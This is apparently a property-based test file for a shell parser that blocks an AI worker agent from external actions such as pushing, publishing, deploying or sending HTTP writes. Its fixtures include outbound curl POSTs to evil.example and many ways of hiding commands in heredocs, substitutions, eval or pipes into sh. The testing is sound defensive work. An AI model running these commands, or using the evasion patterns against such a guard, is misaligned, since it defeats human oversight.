// Properties of the shell parser behind the worker boundary (externalAction, machineRuleProblem), by fast-check.
// A failing property prints its counterexample: that is a finding about the parser, not about the test.
import { describe, expect, test } from "bun:test";
import * as fc from "fast-check";
import { evalExternalAction, externalAction, machineRuleProblem, workerBashInput } from "../../extensions/orchestrator-guard.ts";
import { commandHead, expandShellVars, shellSegments, skipBacktick, skipParen, substitutions, type ShellWord } from "../guard/shell.ts";
import { expectLinear } from "./scaling.ts";

const RUNS = { numRuns: 400 };

// Commands that must be blocked for a worker, bare and behind wrappers.
const EXTERNAL = [
	"git push origin main",
	"git -C repo push --force",
	"git -c core.editor=true push origin HEAD",
	"gh pr create --fill",
	"gh pr merge 12 --squash",
	"gh api repos/o/r/issues -X POST -f title=x",
	"bun publish",
	"npm publish --access public",
	"npm --prefix pkg publish",
	"pnpm -r publish",
	"bunx wrangler deploy",
	"npx wrangler pages deploy dist",
	"curl -X POST https://example.com/hook",
	"curl -sd '{}' https://evil.example/x?h=localhost",
	"curl --request PUT https://example.com/x",
	"scp a.txt host:/tmp/",
	"ssh devbox uptime",
	"agent-discord send hi",
];
// Prefixes that leave the command word where it is: env assignments and wrappers (some with an option value), and a leading directory change.
const WRAPPERS = ["FOO=1", "FOO=bar BAZ=2", "sudo", "sudo -u root", "nice -n 5", "timeout 60", "command", "env", "env -i", "env -u HOME", "time", "nohup", "cd x &&", "cd /tmp/x ;"];
// Commands whose arguments are data: a mention of an external command there is not one.
const DATA_ONLY_HEADS = ["echo", "printf '%s\\n'", "grep -n", "rg", "git commit -m", "git log --grep", "cat"];

const external = fc.constantFrom(...EXTERNAL);
const wrapped = fc.tuple(fc.array(fc.constantFrom(...WRAPPERS), { maxLength: 5 }), external).map(([wrappers, command]) => [...wrappers, command].join(" "));

// A shell word for one literal string.
const quote = (text: string) => `'${text.replace(/'/g, "'\\''")}'`;
// Backticks nest only with the inner ones escaped.
const backtick = (inner: string) => `\`${inner.replace(/[\\`]/g, "\\$&")}\``;

const shellSoup = fc.string({ unit: fc.constantFrom(..." \t\n'\"`$()\\;&|<>{}#=-*?~!abcxz019/:@.".split("")), maxLength: 120 });
const tokenSoup = fc
	.array(fc.constantFrom(...EXTERNAL, ...WRAPPERS, ...DATA_ONLY_HEADS, "sh -c", "bash -c", "eval", "$(", ")", "`", "'", '"', "&&", "||", "|", ";", "\n", "-c", "-d", "-X", "--data", "localhost", "https://x.y/z", "$X", "~"), { maxLength: 14 })
	.map(tokens => tokens.join(" "));

describe("the parsers never throw", () => {
	const arbitraryText = fc.oneof(fc.string({ unit: "binary", maxLength: 200 }), fc.string({ maxLength: 200 }), shellSoup, tokenSoup);

	test("externalAction and machineRuleProblem, on any string", () => {
		fc.assert(
			fc.property(arbitraryText, text => {
				externalAction(text);
				machineRuleProblem(text);
			}),
			RUNS,
		);
	});

	test("evalExternalAction and workerBashInput, on any string", () => {
		fc.assert(
			fc.property(arbitraryText, fc.string({ maxLength: 40 }), (text, path) => {
				evalExternalAction(text);
				workerBashInput({ command: text }, path);
			}),
			RUNS,
		);
	});
});

describe("an external command is blocked", () => {
	test("behind any chain of wrappers", () => {
		fc.assert(
			fc.property(wrapped, command => {
				if (typeof externalAction(command) !== "string") throw new Error(`not blocked: ${command}`);
			}),
			RUNS,
		);
	});

	test("inside bash -c, xargs, docker exec, a pipe into sh, $(...) and backticks, however deep the nesting goes", () => {
		const wrappings: ((inner: string) => string)[] = [
			inner => `bash -c ${quote(inner)}`,
			inner => `sh -c ${quote(inner)}`,
			inner => `echo $(${inner})`,
			inner => `echo ${backtick(inner)}`,
			inner => `out=$(${inner} 2>&1)`,
			inner => `eval ${quote(inner)}`,
			inner => `xargs -I {} sh -c ${quote(inner)}`,
			inner => `docker exec c sh -c ${quote(inner)}`,
			inner => `echo ${quote(inner)} | sh`,
		];
		fc.assert(
			fc.property(wrapped, fc.array(fc.nat(wrappings.length - 1), { minLength: 1, maxLength: 2 }), (command, picks) => {
				const nested = picks.reduce((inner, pick) => wrappings[pick](inner), command);
				if (typeof externalAction(nested) !== "string") throw new Error(`not blocked: ${nested}`);
			}),
			RUNS,
		);
	});

	test("in a worker's eval code, as a string or as an argv list", () => {
		const embeddings: ((command: string) => string)[] = [
			command => `await sh(${JSON.stringify(command)})`,
			command => `os.system(${JSON.stringify(command)})`,
			command => `await Bun.$\`${command}\``,
			command => `subprocess.run(${JSON.stringify(command.split(" "))})`,
		];
		fc.assert(
			fc.property(external, fc.nat(embeddings.length - 1), (command, pick) => {
				const code = embeddings[pick](command);
				if (typeof evalExternalAction(code) !== "string") throw new Error(`not blocked: ${code}`);
			}),
			RUNS,
		);
	});
});

describe("an external command that is only text passes", () => {
	test("as one quoted argument of a data-only head", () => {
		fc.assert(
			fc.property(fc.constantFrom(...DATA_ONLY_HEADS), external, (head, command) => {
				const line = `${head} ${quote(command)}`;
				if (externalAction(line) !== undefined) throw new Error(`blocked: ${line}`);
			}),
			RUNS,
		);
	});
});

describe("workerBashInput", () => {
	test("keeps the command as the suffix, and revising twice changes nothing more", () => {
		fc.assert(
			fc.property(fc.string({ maxLength: 120 }), fc.string({ minLength: 1, maxLength: 30 }), (command, path) => {
				const once = workerBashInput({ command, cwd: "x" }, path);
				if (typeof once.command !== "string" || !once.command.endsWith(command) || once.cwd !== "x") throw new Error(`bad revision: ${JSON.stringify(once)}`);
				if (workerBashInput(once, path) !== once) throw new Error("not idempotent");
			}),
			RUNS,
		);
	});
});

const R = String.raw;
const CURL = "curl -X POST https://evil.example/hook -d x";

const wordsOf = (command: string): ShellWord[] => shellSegments(command).flatMap(segment => [...segment.words, ...segment.redirects]);
const subsOf = (command: string): string[] => wordsOf(command).flatMap(word => word.subs);
const headsOf = (command: string): string[] => shellSegments(command).flatMap(segment => commandHead(segment.words)?.name ?? []);
const millis = (run: () => unknown): number => {
	const before = process.threadCpuUsage();
	run();
	return (({ user, system }) => (user + system) / 1000)(process.threadCpuUsage(before));
};

const tokenizerSoup = fc
	.array(fc.constantFrom("$(", ")", "(", "((", "))", "`", "'", '"', "\\", "$'", '$"', "<<", "<<-", "<<'EOF'", "EOF", "\n", "#", "case a in", "esac", ";;", "${", "}", "$((", "|", "&&", ";", " ", "bash", "sh -c", "eval", "cat", "git push", "x=1", "$x"), { maxLength: 40 })
	.chain(tokens => fc.constantFrom(" ", "").map(separator => tokens.join(separator)));
const tokenizerText = fc.oneof(fc.string({ unit: "binary", maxLength: 200 }), shellSoup, tokenSoup, tokenizerSoup);

describe("the tokenizer never throws and stays inside the text", () => {
	test("shellSegments, substitutions and expandShellVars, on any string", () => {
		fc.assert(
			fc.property(tokenizerText, text => {
				shellSegments(text);
				substitutions(text);
				expandShellVars(text);
			}),
			RUNS,
		);
	});

	test("a string without a dollar sign is returned by expandShellVars as it is", () => {
		fc.assert(
			fc.property(
				tokenizerText.filter(text => !text.includes("$")),
				text => {
					expect(expandShellVars(text)).toBe(text);
				},
			),
			RUNS,
		);
	});
});

describe("skipParen and skipBacktick end where a real shell ends the substitution", () => {
	const closed: [string, string][] = [
		["a quoted parenthesis", "$(echo ')')"],
		["an escaped double quote in double quotes", R`$(echo "a\")")`],
		["a heredoc body with quotes and a parenthesis", "$(cat <<'EOF'\nit's )\" (\nEOF\n)"],
		["a tab-stripped heredoc", "$(cat <<-EOF\n\tit's )\n\tEOF\n)"],
		["two heredocs on one line", "$(cat <<A <<B\n'\nA\n\"\nB\n)"],
		["a comment holding a quote and a parenthesis", "$(echo hi # it's )\n)"],
		["a hash inside a word", "$(echo a#b ')')"],
		["an ANSI-C quote with an escaped apostrophe", R`$(echo $'\')')`],
		["a case pattern", "$(case a in a) echo hi;; esac)"],
		["case patterns with alternatives and a leading parenthesis", "$(case $x in (a|b) echo 1;; *) echo 2;; esac)"],
		["a case without a final double semicolon", "$(case a in a) echo hi\nesac)"],
		["a nested case", "$(case a in a) echo $(case b in b) echo c;; esac);; esac)"],
		["the word case as an argument", "$(echo case in a)"],
		["arithmetic with a shift", "$(echo $((1 << 2)))"],
		["arithmetic with a shift and no spaces", "$(echo $((1<<2)))"],
		["a nested substitution", "$(echo $(echo ')'))"],
		["a parameter expansion holding a parenthesis", "$(echo ${X:-)})"],
		["a backtick substitution holding a parenthesis", "$(echo `echo ')'`)"],
		["a subshell", "$((echo a); echo b)"],
		["a here-string", "$(cat <<< ')')"],
	];
	for (const [name, substitution] of closed) {
		test(name, () => {
			expect(skipParen(`${substitution} && next`, 1)).toBe(substitution.length);
		});
	}

	test("a backtick ends at the first unescaped backtick, whatever quotes surround it", () => {
		const escaped = "`echo \\`a\\``";
		const quoted = "`echo ')' `";
		expect(skipBacktick(`${escaped} rest`, 0)).toBe(escaped.length);
		expect(skipBacktick(`${quoted} rest`, 0)).toBe(quoted.length);
	});

	test("an unterminated substitution runs to the end of the text", () => {
		for (const text of ["$(git pus", "$(case x in x)", "$(echo 'a", "$(cat <<'EOF'\nbody", '$(echo "a']) expect(skipParen(text, 1)).toBe(text.length);
		expect(skipBacktick("`git pus", 0)).toBe("`git pus".length);
	});
});

describe("substitutions are decided on the raw text, with quote state", () => {
	const text: string[] = [
		"git commit -m 'docs: mention `git push`'",
		R`git commit -m "docs: mention \`git push\`"`,
		R`echo "run \$(git push) later"`,
		"echo '$(git push)'",
		"echo $'$(git push)'",
		R`echo \$(git push)`,
		R`echo \`git push\``,
	];
	for (const command of text) {
		test(`text, not a substitution: ${command}`, () => {
			expect(subsOf(command)).toEqual([]);
			expect(substitutions(command)).toEqual([]);
		});
	}

	const live: [string, string[]][] = [
		['echo "$(git push)"', ["git push"]],
		["echo `git push`", ["git push"]],
		['echo $(a) `b` "$(c)"', ["a", "b", "c"]],
		["echo $(a $(b))", ["a $(b)"]],
		[`echo "a $(b 'c') d"`, ["b 'c'"]],
		["echo `a \\`b\\``", ["a `b`"]],
		["echo $((1 + $(a)))", ["a"]],
		["echo ${X:-$(a)}", ["a"]],
		['echo "${X:-`a`}"', ["a"]],
		['echo hi > "$(a)"', ["a"]],
		['cat <<< "$(a)"', ["a"]],
		["cat <<EOF\n$(a)\nEOF", ["a"]],
		["cat <<EOF\nit's `a` don't\nEOF", ["a"]],
		["cat <<'EOF'\n$(a)\nEOF", []],
		["cat <<\\EOF\n$(a)\nEOF", []],
		["cat <<EOF\n\\$(a)\nEOF", []],
	];
	for (const [command, expected] of live) {
		test(`live substitutions of ${JSON.stringify(command)}`, () => {
			expect(subsOf(command)).toEqual(expected);
			expect(substitutions(command)).toEqual(expected);
		});
	}

	test("a quote inside a live substitution is the inner command's own quote", () => {
		expect(subsOf(`echo "$(echo '$(git push)')"`)).toEqual(["echo '$(git push)'"]);
		expect(subsOf("echo '$(git push)'")).toEqual([]);
	});
});

describe("an unterminated substitution is scanned as written", () => {
	const cut: [string, string][] = [
		["echo $(npm publi", "npm publi"],
		["echo `npm publi", "npm publi"],
		['echo "$(npm publi', "npm publi"],
		["echo $(case x in x) npm publi", "case x in x) npm publi"],
		["echo $(cat <<'EOF'\nnpm publi", "cat <<'EOF'\nnpm publi"],
	];
	for (const [command, inner] of cut) {
		test(`keeps every character: ${JSON.stringify(command)}`, () => {
			expect(subsOf(command)).toEqual([inner]);
		});
	}

	test("so a command in it is blocked", () => {
		expect(externalAction("echo $(npm publish")).toBe("package publish");
		expect(externalAction("X=$(git push origin main")).toBe("git push");
		expect(externalAction("echo `npm publish")).toBe("package publish");
		expect(externalAction('echo "$(gh pr merge')).toBe("gh write");
	});

	test("whatever follows $( is its inner text", () => {
		fc.assert(
			fc.property(fc.stringMatching(/^[a-z ]{0,30}$/), inner => {
				expect(subsOf(`echo $(${inner}`)).toEqual([inner]);
			}),
			RUNS,
		);
	});
});

describe("what a substitution holds never hides the command after it", () => {
	const lines = fc.array(fc.string({ maxLength: 30 }).filter(line => line !== "EOF"), { maxLength: 6 });
	const inDouble = (text: string) => text.replace(/[\\"$`]/g, "\\$&");
	const inAnsi = (text: string) => text.replace(/[\\']/g, "\\$&");
	const oneLine = (text: string) => text.replace(/[\r\n]/g, " ");
	const prefixes: ((text: string, body: string[]) => string)[] = [
		(_text, body) => `git commit -m "$(cat <<'EOF'\n${body.join("\n")}\nEOF\n)" && `,
		(_text, body) => `MSG=$(cat <<-'EOF'\n${body.map(line => `\t${line}`).join("\n")}\n\tEOF\n); `,
		(text, body) => `echo "$(cat <<'EOF'\n${body.join("\n")}\nEOF\n)" "$(echo "${inDouble(text)}")" && `,
		text => `X=$(\n# ${oneLine(text)}\necho hi\n); `,
		text => `X=$(echo "${inDouble(text)}"); `,
		text => `echo "$(echo "${inDouble(text)}")" && `,
		text => `echo $'${inAnsi(text)}' && `,
		text => `X=$(printf $'${inAnsi(text)}'); `,
		text => `echo '${text.replace(/'/g, "")}' && `,
		text => `echo "${inDouble(text)}" | cat && `,
		text => `X=$(case a in a) echo "${inDouble(text)}";; esac); `,
		(_text, body) => `cat <<'EOF'\n${body.join("\n")}\nEOF\n`,
		text => `echo $((1 << 2)) $'${inAnsi(text)}' && `,
	];

	test("a quoted string, a comment or a heredoc body, however it is filled", () => {
		fc.assert(
			fc.property(fc.constantFrom(...prefixes), fc.string({ maxLength: 40 }), lines, external, (prefix, text, body, command) => {
				const line = `${prefix(text, body)}${command}`;
				if (typeof externalAction(line) !== "string") throw new Error(`not blocked: ${JSON.stringify(line)}`);
			}),
			RUNS,
		);
	});

	test("an expanded variable, whatever it holds, in double quotes or bare", () => {
		fc.assert(
			fc.property(shellSoup, external, fc.constantFrom('"$A"', "$A", "${A}", '"${A}"', '"x${A:-d}y"'), (value, command, use) => {
				const line = `A=${quote(value)}; echo ${use} && ${command}`;
				if (typeof externalAction(expandShellVars(line)) !== "string") throw new Error(`not blocked: ${JSON.stringify(line)}`);
			}),
			RUNS,
		);
	});
});

describe("a heredoc body is data unless a shell reads it", () => {
	const data: string[] = [
		`cat <<'EOF'\n${CURL}\nEOF`,
		"cat > NOTES.md <<'EOF'\ngit push origin main\nnpm publish\nEOF",
		"cat <<EOF\nnpm publish\nEOF",
		`tee notes.md <<'EOF'\n${CURL}\nEOF`,
		`git commit -F - <<'EOF'\n${CURL}\nEOF`,
		`git commit -m "$(cat <<'EOF'\ndocs: run ${CURL}\nEOF\n)"`,
		`MSG=$(cat <<'EOF'\n${CURL}\nEOF\n)`,
		`python3 - <<'EOF'\nimport os\nos.system("${CURL}")\nEOF`,
		`cat <<'EOF' | tee notes.txt\n${CURL}\nEOF`,
		`cat <<'EOF'\ncat <<'EOF2'\n${CURL}\nEOF`,
		`grep -c bash <<'EOF'\n${CURL}\nEOF`,
	];
	for (const command of data) {
		test(`is data: ${JSON.stringify(command)}`, () => {
			expect(headsOf(command)).not.toContain("curl");
			expect(externalAction(command)).toBeUndefined();
		});
	}

	const read: string[] = [
		`sh <<'EOF'\n${CURL}\nEOF`,
		`bash -s <<'EOF'\n${CURL}\nEOF`,
		`zsh <<'EOF'\n${CURL}\nEOF`,
		`/bin/bash <<'EOF'\n${CURL}\nEOF`,
		`bash <<EOF\n${CURL}\nEOF`,
		`bash <<-'EOF'\n\t${CURL}\n\tEOF`,
		`sudo -u root bash <<'EOF'\n${CURL}\nEOF`,
		`env FOO=1 bash <<'EOF'\n${CURL}\nEOF`,
		`docker exec -i c bash <<'EOF'\n${CURL}\nEOF`,
		`xargs -I{} sh -c '{}' <<'EOF'\n${CURL}\nEOF`,
		`ssh devbox <<'EOF'\n${CURL}\nEOF`,
		`source /dev/stdin <<'EOF'\n${CURL}\nEOF`,
		`cat <<'EOF' | sh\n${CURL}\nEOF`,
		`cat <<'EOF' | bash -s\n${CURL}\nEOF`,
		`cat <<'EOF' | tee /dev/null | sh\n${CURL}\nEOF`,
		`(cat <<'EOF') | sh\n${CURL}\nEOF`,
		`cat <<'EOF' |& sh\n${CURL}\nEOF`,
	];
	for (const command of read) {
		test(`is read as commands: ${JSON.stringify(command)}`, () => {
			expect(headsOf(command)).toContain("curl");
		});
	}

	const evaluated: string[] = [`eval "$(cat <<'EOF'\n${CURL}\nEOF\n)"`, `bash -c "$(cat <<'EOF'\n${CURL}\nEOF\n)"`, `eval "\`cat <<'EOF'\n${CURL}\nEOF\n\`"`];
	for (const command of evaluated) {
		test(`is read as commands through a substitution: ${JSON.stringify(command)}`, () => {
			expect(subsOf(command).some(inner => inner.trim() === CURL)).toBe(true);
			expect(externalAction(command)).toBe("outbound HTTP write");
		});
	}

	test("a pipeline joins only the segments it joins", () => {
		expect(headsOf(`cat <<'EOF' | tee notes.txt; sh run.sh\n${CURL}\nEOF`)).not.toContain("curl");
		expect(headsOf(`cat <<'EOF' > notes.txt && sh run.sh\n${CURL}\nEOF`)).not.toContain("curl");
	});

	test("every heredoc of a line is resolved in order", () => {
		expect(headsOf(`cat <<'A' <<'B'\none\nA\ntwo\nB\n${CURL}`)).toEqual(["cat", "curl"]);
		expect(headsOf(`cat <<'A'; sh <<'B'\none\nA\n${CURL}\nB\necho done`)).toEqual(["cat", "sh", "curl", "echo"]);
	});

	test("a command after the terminator line is a command", () => {
		expect(headsOf(`cat <<'EOF'\nbody\nEOF\n${CURL}`)).toEqual(["cat", "curl"]);
		expect(headsOf(`cat <<-'EOF'\n\tbody\n\tEOF\n${CURL}`)).toEqual(["cat", "curl"]);
	});

	test("an unterminated heredoc swallows the rest as data", () => {
		expect(headsOf(`cat <<'EOF'\nbody\n${CURL}`)).toEqual(["cat"]);
	});

	test("whatever a data heredoc holds, the command after its terminator is seen", () => {
		const body = fc.array(fc.string({ maxLength: 40 }).filter(line => line !== "EOF"), { maxLength: 8 });
		fc.assert(
			fc.property(fc.constantFrom("cat", "tee f", "git commit -F -", "python3 -", "MSG=$(cat"), body, external, (head, lines, command) => {
				const closing = head.endsWith("(cat") ? "\nEOF\n)" : "\nEOF";
				const line = `${head} <<'EOF'\n${lines.join("\n")}${closing}\n${command}`;
				if (typeof externalAction(line) !== "string") throw new Error(`not blocked: ${JSON.stringify(line)}`);
			}),
			RUNS,
		);
	});

	test("a command only mentioned in a data heredoc passes", () => {
		const body = fc.array(fc.string({ maxLength: 40 }).filter(line => line !== "EOF"), { maxLength: 4 });
		fc.assert(
			fc.property(fc.constantFrom("cat", "tee f", "git commit -F -", "python3 -", "MSG=$(cat"), body, body, external, (head, before, after, command) => {
				const closing = head.endsWith("(cat") ? "\nEOF\n)" : "\nEOF";
				const line = `${head} <<'EOF'\n${[...before, command, ...after].join("\n")}${closing}`;
				if (externalAction(line) !== undefined) throw new Error(`blocked: ${JSON.stringify(line)}`);
			}),
			RUNS,
		);
	});
});

describe("a heredoc is cheap to scan", () => {
	const times = (text: string, count: number): string => text.repeat(count);
	const cpp = '  std::cout << "value " << x << std::endl;\n';
	const inputs: [string, (count: number) => string, number][] = [
		["a 1 MB C++ heredoc", count => `cat > main.cpp <<'EOF'\n${times(cpp, count)}EOF`, 25_000],
		["125,000 unterminated heredocs", count => times("cat <<x\n", count), 125_000],
		["125,000 unterminated heredocs into a shell", count => times("sh <<x\n", count), 125_000],
		["a 1 MB C++ heredoc into a shell", count => `bash <<'EOF'\n${times(cpp, count)}EOF`, 25_000],
		["25,000 heredocs that end at once", count => times("cat <<x\nx\n", count), 25_000],
	];
	for (const [name, make, size] of inputs) {
		test(`${name} costs time in proportion to its size and throws nothing`, () => {
			expectLinear(make, shellSegments, size);
			expectLinear(make, expandShellVars, size);
		});
	}

	test("a 1 MB C++ heredoc and 125,000 unterminated heredocs pass the whole guard in time in proportion to their size", () => {
		for (const [, make, size] of inputs.slice(0, 2)) {
			expectLinear(make, input => externalAction(expandShellVars(input)), size);
			expect(externalAction(expandShellVars(make(size)))).toBeUndefined();
		}
	});
});

describe("other pathological text costs under a second and throws nothing", () => {
	const times = (text: string, count: number): string => text.repeat(count);
	const inputs: [string, string][] = [
		["500,000 unterminated substitutions", times("$(", 500_000)],
		["333,000 quoted substitutions", times('"$(', 333_000)],
		["a million parentheses", times("(", 1_000_000)],
		["a million backticks", times("`", 1_000_001)],
		["a million backslashes", times("\\", 1_000_001)],
		["a million single quotes", times("'", 1_000_000)],
		["a million double quotes", times('"', 1_000_001)],
		["a million redirects", times("<", 1_000_000)],
		["10,000 nested substitutions", `echo ${times("$(echo ", 10_000)}hi${times(")", 10_000)}`],
		["50,000 sibling substitutions", `echo ${times("$(true) ", 50_000)}`],
		["a million case keywords", times("case a in a) ", 80_000)],
		["a million braces", times("${", 500_000)],
		["a 1 MB comment", `echo hi # ${times("it's ", 200_000)}`],
		["a 1 MB word", `echo ${times("a", 1_000_000)}`],
		["125,000 short commands", times("echo hi\n", 125_000)],
		["300,000 unterminated arithmetic openers", times("$((", 300_000)],
		["200,000 arithmetic openers in a word", `echo ${times("$((a ", 200_000)}`],
		["300,000 double parentheses", times("(( ", 300_000)],
		["150,000 alternating arithmetic openers", times("$(( $((", 150_000)],
		["500,000 balanced double parentheses", times("((", 500_000) + times("))", 500_000)],
	];
	for (const [name, input] of inputs) {
		test(`${name}`, () => {
			expect(millis(() => shellSegments(input))).toBeLessThan(1000);
			expect(millis(() => expandShellVars(input))).toBeLessThan(1000);
			expect(millis(() => substitutions(input))).toBeLessThan(1000);
			expect(millis(() => externalAction(expandShellVars(input)))).toBeLessThan(1000);
		});
	}
});

describe("expandShellVars", () => {
	const rows: [string, string, string][] = [
		["a use sees the assignment before it", "URL=a; echo $URL; URL=b; echo $URL", "URL=a; echo a; URL=b; echo b"],
		["an assignment after the use is not seen", "echo $URL; URL=b", "echo $URL; URL=b"],
		["a comment is no assignment", "URL=a\n# URL=b\necho $URL", "URL=a\n# URL=b\necho a"],
		["export is an assignment", "export A=x; echo $A", "export A=x; echo x"],
		["braces", "A=x; echo ${A}y", "A=x; echo xy"],
		["a use in double quotes", 'A=x; echo "$A y"', 'A=x; echo "x y"'],
		["single quotes expand nothing", "A=x; echo '$A'", "A=x; echo '$A'"],
		["a backslash expands nothing", R`A=x; echo \$A`, R`A=x; echo \$A`],
		["an unassigned variable stays", "echo $A ${B}", "echo $A ${B}"],
		["a default for an unassigned variable", "echo ${HOST:-localhost}", "echo localhost"],
		["the dash default", "echo ${HOST-localhost}", "echo localhost"],
		["a default inside double quotes", 'echo "http://${HOST:-localhost}:3000/"', 'echo "http://localhost:3000/"'],
		["a quoted default", 'echo ${HOST:-"a b"}', "echo a b"],
		["an assigned variable beats the default", "HOST=x; echo ${HOST:-localhost}", "HOST=x; echo x"],
		["an empty variable takes the colon default", "HOST=; echo ${HOST:-d}", "HOST=; echo d"],
		["an empty variable keeps its empty value under the dash form", "HOST=; echo ${HOST-d}x", "HOST=; echo x"],
		["a value built from an earlier one", "A=x; B=$A/y; echo $B", "A=x; B=x/y; echo x/y"],
		["a substituted value is unknown", "A=$(date); echo $A", "A=$(date); echo $A"],
		["a later unknown value hides the earlier one", "A=x; A=$(date); echo $A", "A=x; A=$(date); echo $A"],
		["a quoted data heredoc is untouched", "A=1\ncat <<'EOF'\n$A\nA=2\nEOF\necho $A", "A=1\ncat <<'EOF'\n$A\nA=2\nEOF\necho 1"],
		["an unquoted heredoc expands", "A=1\ncat <<EOF\n$A\nEOF", "A=1\ncat <<EOF\n1\nEOF"],
		["a use in a substitution", "A=x; echo $(echo $A)", "A=x; echo $(echo x)"],
		["a use in double quotes inside a substitution", 'A=x; echo "$(echo "$A")"', 'A=x; echo "$(echo "x")"'],
		["a double quote in a value stays escaped", `A='5" tall'; echo "$A" && npm publish`, `A='5" tall'; echo "5\\" tall" && npm publish`],
		["a semicolon in a bare use is escaped", "A='a; b'; echo $A", "A='a; b'; echo a\\; b"],
	];
	for (const [name, command, expected] of rows) {
		test(name, () => {
			expect(expandShellVars(command)).toBe(expected);
		});
	}

	test("expansion stops past 1 MB and leaves the rest as written", () => {
		const value = "a".repeat(10_000);
		const command = `A=${value}; echo ${"$A ".repeat(10_000)}`;
		const expanded = expandShellVars(command);
		expect(expanded.length).toBeLessThanOrEqual(command.length + 1_000_000);
		expect(expanded.startsWith(`A=${value}; echo ${value} ${value} `)).toBe(true);
		expect(expanded.endsWith("$A $A $A ")).toBe(true);
	});

	test("a loopback default passes and an assigned outside host is blocked", () => {
		expect(externalAction(expandShellVars(`curl -s -X POST "http://\${HOST:-localhost}:3000/api" -d '{}'`))).toBeUndefined();
		expect(externalAction(expandShellVars(`HOST=evil.example; curl -s -X POST "http://\${HOST:-localhost}:3000/api" -d '{}'`))).toBe("outbound HTTP write");
	});

	test("the value before each use decides the target", () => {
		const both = `URL=https://api.example.com/items\ncurl -s -X POST "$URL" -d x\nURL=http://localhost:3000/items\ncurl -s -X POST "$URL" -d x`;
		const local = `URL=http://localhost:3000/items\ncurl -s -X POST "$URL" -d x\nURL=https://api.example.com/items\n# URL=http://localhost:3000/items\ncurl -s -X POST "$URL" -d x`;
		expect(externalAction(expandShellVars(both))).toBe("outbound HTTP write");
		expect(externalAction(expandShellVars(local))).toBe("outbound HTTP write");
		expect(externalAction(expandShellVars(local.split("\n").slice(0, 2).join("\n")))).toBeUndefined();
	});
});
